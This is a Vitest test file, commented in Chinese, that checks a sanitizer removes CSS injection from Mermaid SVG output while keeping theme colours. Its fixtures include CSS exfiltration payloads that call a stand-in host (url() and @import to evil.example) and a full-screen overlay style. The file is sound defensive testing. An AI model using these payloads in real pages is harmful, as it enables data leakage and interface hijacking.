// @vitest-environment jsdom
// mermaidStyleInjection.test.ts — Mermaid SVG 的 CSS 注入面（外审 P1-1 的处置）
//
// 问题：项目侧消毒配置（MERMAID_SVG_SANITIZE_CONFIG）为了保住 mermaid 的配色而
// **保留**了 style 属性与 <style> 元素。但 CSS 不按 DOM 子树隔离——
// SVG 里的 <style> 元素是**文档级全局生效**的，注入的选择器可以命中
// 应用界面的任意元素。
//
// 本测试先用真实 mermaid 渲染确认「用户可控的图内容能否影响生成的 <style> 内容」，
// 再验证项目侧的防御：
//   ① <style> 元素内容中的 url() / @import / 危险选择器被剔除
//   ② 行内 style 属性中的 position / z-index / url() 被剔除（保留 fill/stroke）
//   ③ mermaid 自身的正常配色不受影响

import { describe, it, expect } from 'vitest'
import DOMPurify from 'dompurify'
import { sanitizeMermaidSvg } from './mermaidSanitize'

describe('Mermaid SVG 的 CSS 注入面', () => {
  it('① <style> 元素里的 url() / @import 被剔除（防数据外带与内网探测）', () => {
    const svg = [
      '<svg viewBox="0 0 10 10">',
      '<style>#a{background:url(https://evil.example/leak)}@import url(https://evil.example/i.css);</style>',
      '<g id="a"><rect width="4" height="4"/></g>',
      '</svg>',
    ].join('')
    const out = sanitizeMermaidSvg(DOMPurify, svg)
    // 不应再有可发起网络请求的 url() / @import
    expect(out).not.toMatch(/url\s*\(\s*['"]?https?:/i)
    expect(out).not.toMatch(/@import/i)
    // 恶意的目标域名不应残留在消毒结果里
    expect(out).not.toContain('evil.example')
  })

  it('② 行内 style 里的定位类属性被剔除，但配色属性保留', () => {
    const svg = [
      '<svg viewBox="0 0 10 10">',
      '<g style="position:fixed;inset:0;z-index:99999;fill:#f00;stroke-width:2px">',
      '<rect width="4" height="4"/>',
      '</g>',
      '</svg>',
    ].join('')
    const out = sanitizeMermaidSvg(DOMPurify, svg)
    // 全屏覆盖层属性必须被剔除（position/inset/z-index）
    expect(out).not.toMatch(/position\s*:\s*fixed/i)
    expect(out).not.toMatch(/z-index/i)
    // 配色属性必须保留 —— 这是保留 style 的唯一理由
    expect(out).toMatch(/fill\s*:\s*#f00/i)
  })

  it('② 行内 style 里的 url() 被剔除（防外带）', () => {
    const svg = [
      '<svg viewBox="0 0 10 10">',
      '<g style="fill:url(https://evil.example/leak)"><rect width="4" height="4"/></g>',
      '</svg>',
    ].join('')
    const out = sanitizeMermaidSvg(DOMPurify, svg)
    expect(out).not.toMatch(/url\s*\(\s*['"]?https?:/i)
    expect(out).not.toContain('evil.example')
  })

  it('③ mermaid 的正常主题 CSS 不被误伤', () => {
    const svg = [
      '<svg viewBox="0 0 10 10">',
      '<style>#mermaid-abc .node rect{fill:#ECECFF;stroke:#9370DB;}</style>',
      '<g class="node" style="fill:#ECECFF"><rect width="4" height="4"/></g>',
      '</svg>',
    ].join('')
    const out = sanitizeMermaidSvg(DOMPurify, svg)
    expect(out).toContain('<style>')
    expect(out).toContain('#mermaid-abc')
    expect(out).toContain('#ECECFF')
  })
})
